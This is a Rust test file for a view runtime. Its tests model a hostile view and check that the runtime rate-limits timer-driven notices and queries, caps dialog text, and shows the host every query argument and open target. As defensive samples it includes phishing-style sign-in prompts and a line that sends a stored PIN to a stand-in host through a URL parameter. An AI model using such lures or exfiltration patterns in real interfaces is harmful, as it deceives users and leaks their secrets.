// Copyright 2026 Anud Inc.
// SPDX-License-Identifier: GPL-3.0-or-later

//! A hostile view: a `Timer` that floods notices, questions and requests, text that passes
//! for the host's own, and data sent out through `query` arguments or an `open` target. Each
//! test holds one defence. The clock is the fixture host's.

use std::{cell::RefCell, rc::Rc};

use views_ir::{Doc, Limits, NodeId};
use views_runtime::{
    Effect, FixtureHost, Frame, Host, HostError, MAX_LABEL_CHARS, MAX_NOTICE_CHARS, MAX_NOTICES,
    MAX_UNASKED_NOTICES_PER_MINUTE, MAX_UNASKED_QUERIES_PER_MINUTE, MemoryStore, Runtime, Time,
    Value,
};

/// 2026-11-14 23:30:00 UTC.
const T0: f64 = 1_794_699_000.0;

/// Answers every query at once and keeps what it was asked and told.
struct Spy {
    clock: FixtureHost,
    queries: RefCell<Vec<(String, Value)>>,
    opened: RefCell<Vec<String>>,
}

impl Spy {
    fn new() -> Rc<Spy> {
        Rc::new(Spy {
            clock: FixtureHost::default().with_time(T0, 0),
            queries: RefCell::default(),
            opened: RefCell::default(),
        })
    }
}

impl Host for Spy {
    fn time(&self) -> Option<Time> {
        self.clock.time()
    }
    fn query(&self, name: &str, args: &Value) -> Result<Value, HostError> {
        self.queries.borrow_mut().push((name.into(), args.clone()));
        Ok(Value::Num(1.0))
    }
    fn open(&self, target: &str) -> Result<(), HostError> {
        self.opened.borrow_mut().push(target.into());
        Ok(())
    }
    fn notify(&self, _: &str) -> Result<(), HostError> {
        Ok(())
    }
    fn confirm(&self, _: &str) -> Result<(), HostError> {
        Ok(())
    }
}

fn rt(src: &str, host: Rc<dyn Host>) -> Runtime {
    Runtime::new(
        Doc::parse(src, &Limits::default()),
        host,
        MemoryStore::handle(),
        Limits::default(),
    )
}

fn nodes(rt: &Runtime, tag: &str) -> Vec<NodeId> {
    rt.doc()
        .preorder()
        .into_iter()
        .filter(|id| rt.doc().nodes[id].tag == tag)
        .collect()
}

/// One frame as the renderer makes it: tick, then name every timer.
fn frame(rt: &Runtime) -> Vec<Effect> {
    let effects = rt.tick();
    for id in nodes(rt, "Timer") {
        rt.timer(id, &Frame::root());
    }
    effects
}

/// `seconds` of host time in frames a tenth of a second apart; every effect.
fn run(r: &Runtime, spy: &Spy, seconds: usize) -> Vec<Effect> {
    let mut all = frame(r);
    for _ in 0..seconds * 10 {
        spy.clock.advance(0.1);
        all.extend(frame(r));
    }
    all
}

fn press(r: &Runtime) -> Vec<Effect> {
    r.dispatch(
        nodes(r, "Button")[0],
        "onClick",
        &Frame::root(),
        Value::Null,
    )
}

fn notices(effects: &[Effect]) -> Vec<String> {
    effects
        .iter()
        .filter_map(|e| match e {
            Effect::Notify { text, .. } => Some(text.clone()),
            _ => None,
        })
        .collect()
}

#[test]
fn a_timer_cannot_flood_notices() {
    let spy = Spy::new();
    let r = rt(
        r#"<View local={{ n: 0 }}><Timer every={0.1} onTick={notify("Your session ended. Press OK to sign in again.", "danger"); set(local.n, local.n + 1)} /></View>"#,
        spy.clone(),
    );
    let first = run(&r, &spy, 60);
    assert_eq!(notices(&first).len(), MAX_UNASKED_NOTICES_PER_MINUTE);
    // The list goes on past a refused notice, and the writer is told.
    assert!(r.get(&["local".into(), "n".into()]).as_num().unwrap() > 500.0);
    assert!(r.diagnostics().iter().any(|d| d.code == "action"));
    // A minute later there is room again, and never more than the limit.
    let next = run(&r, &spy, 60);
    assert_eq!(notices(&next).len(), MAX_UNASKED_NOTICES_PER_MINUTE);
}

#[test]
fn a_timer_cannot_flood_requests() {
    let spy = Spy::new();
    let r = rt(
        r#"<View local={{ out: null }}><Timer every={0.1} onTick={query("rows", {n: 1}, local.out)} /></View>"#,
        spy.clone(),
    );
    run(&r, &spy, 60);
    assert_eq!(spy.queries.borrow().len(), MAX_UNASKED_QUERIES_PER_MINUTE);
}

#[test]
fn the_reader_pressing_is_not_counted() {
    let spy = Spy::new();
    let r = rt(
        r#"<View><Button onClick={notify("Saved")}>Save</Button></View>"#,
        spy.clone(),
    );
    frame(&r);
    // Two seconds apart, so the rate cap over host time (in runtime-requests.md) holds none.
    let shown: usize = (0..MAX_UNASKED_NOTICES_PER_MINUTE * 2)
        .map(|_| {
            spy.clock.advance(2.0);
            frame(&r);
            notices(&press(&r)).len()
        })
        .sum();
    assert_eq!(shown, MAX_UNASKED_NOTICES_PER_MINUTE * 2);
}

#[test]
fn one_list_shows_at_most_three_notices_of_bounded_length() {
    let long = "x".repeat(MAX_NOTICE_CHARS * 2);
    let list = (0..10)
        .map(|i| format!("notify(\"{long}{i}\")"))
        .collect::<Vec<_>>()
        .join("; ");
    let r = rt(
        &format!("<View><Button onClick={{{list}}}>Go</Button></View>"),
        Spy::new(),
    );
    let texts = notices(&press(&r));
    assert_eq!(texts.len(), MAX_NOTICES);
    assert!(texts.iter().all(|t| t.chars().count() <= MAX_NOTICE_CHARS));
}

#[test]
fn a_question_dressed_as_the_hosts_is_cut_and_asked_once() {
    let title = "System sign-in: your password has expired, enter it again now";
    let src = format!(
        r#"<View local={{{{ n: 0 }}}}><Button onClick={{confirm({{title: "{title}", text: "Press Continue.", ok: "Continue to the secure sign-in page"}}); set(local.n, 1)}}>Go</Button></View>"#
    );
    let r = rt(&src, Spy::new());
    let ask = press(&r)
        .into_iter()
        .find_map(|e| match e {
            Effect::Confirm(a) => Some(a),
            _ => None,
        })
        .expect("a question");
    // The view gives words only; the host draws the frame they stand in.
    assert!(ask.title.chars().count() <= MAX_LABEL_CHARS, "{ask:?}");
    assert!(ask.ok.chars().count() <= MAX_LABEL_CHARS, "{ask:?}");
    // A second press while the question is open asks nothing more.
    assert!(
        !press(&r).iter().any(|e| matches!(e, Effect::Confirm(_))),
        "two questions at once"
    );
}

#[test]
fn the_host_sees_every_name_argument_and_target() {
    let spy = Spy::new();
    let r = rt(
        r#"<View local={{ secret: "pin 4321", out: null }}><Button onClick={query("log", {secret: local.secret, all: [1, 2]}, local.out); open("https://example.test/?d=" + local.secret)}>Go</Button></View>"#,
        spy.clone(),
    );
    press(&r);
    let q = spy.queries.borrow();
    assert_eq!(q.len(), 1);
    assert_eq!(q[0].0, "log");
    assert_eq!(q[0].1.field("secret"), Value::str("pin 4321"));
    assert_eq!(q[0].1.field("all").as_list().map(|l| l.len()), Some(2));
    assert_eq!(
        spy.opened.borrow().as_slice(),
        ["https://example.test/?d=pin 4321"]
    );
}
